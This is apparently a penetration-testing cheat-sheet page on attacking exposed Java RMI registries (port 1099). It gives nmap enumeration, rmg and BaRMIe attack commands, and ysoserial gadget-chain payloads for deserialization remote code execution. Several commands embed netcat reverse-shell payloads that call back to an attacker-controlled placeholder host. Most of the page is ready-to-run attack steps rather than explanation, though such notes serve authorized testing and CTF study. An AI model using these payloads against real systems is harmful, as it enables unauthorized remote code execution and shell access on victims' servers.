---
tags: [service]
---
# 1099 - Java RMI

> Java Remote Method Invocation registry. Because RMI moves **serialized Java objects**, an exposed registry is
> a prime target for deserialization RCE via ysoserial gadget chains.
> Related: [[Service Enumeration Methodology]] · [[Insecure Deserialization]] · [[Public Exploit Research]] · [[Reverse and Bind Shells]]

## What it is
RMI lets Java programs call methods on remote objects. The **RMI registry** (default 1099) is a directory of
exposed remote objects; the objects themselves listen on other (often random) ports. The key fact: RMI
communication is **Java serialization on the wire**, so a vulnerable endpoint that deserializes attacker data →
RCE via [[Insecure Deserialization]]. Also seen behind JMX (management) endpoints.

## First moves — enumerate the registry
```bash
nmap -p1099 -sV --script "rmi-dumpregistry,rmi-vuln-classloader" $IP
```
`rmi-dumpregistry` lists the bound objects and the classes/ports behind them — your map of what's callable.

## The exploitation tool: remote-method-guesser (rmg)
`rmg` is the modern Swiss-army knife for RMI — enumerate, then attack:
```bash
rmg enum $IP 1099                              # full recon: services, codebase, known vulns
rmg guess $IP 1099                             # brute remote method signatures
# Deserialization attack against a bound object (uses ysoserial gadgets):
rmg serial $IP 1099 CommonsCollections6 "nc -e /bin/sh <you> 4444" --bound-name <name>
```
Older but classic:
```bash
# BaRMIe — enumerate + attack RMI:
java -jar BaRMIe.jar -enum $IP 1099
java -jar BaRMIe.jar -attack $IP 1099
```

## Manual deserialization with ysoserial
If a method accepts an `Object`, feed it a gadget-chain payload:
```bash
java -jar ysoserial.jar CommonsCollections5 'nc <you> 4444 -e /bin/bash' > payload.bin
# deliver via rmg/BaRMIe or a custom client, matching the app's classpath gadget
```
Try multiple gadget chains (`CommonsCollections1..7`, `Groovy1`, etc.) — success depends on which libraries are
on the target classpath. → [[Insecure Deserialization]] · [[Reverse and Bind Shells]]

## Pitfalls  #rabbit-hole
- The registry (1099) points at objects on **other ports** — make sure those are reachable, or the callback fails.
- Deserialization needs a **matching gadget** on the target classpath — no single chain always works; iterate.
- RMI can advertise a hostname/IP the client must reach back to (`java.rmi.server.hostname`); on odd networks
  this breaks callbacks — may need a pivot. → [[Pivoting MOC]]
- JMX (often paired) has its own auth-bypass/`mlet` RCE path — check for it if plain RMI is a dead end.
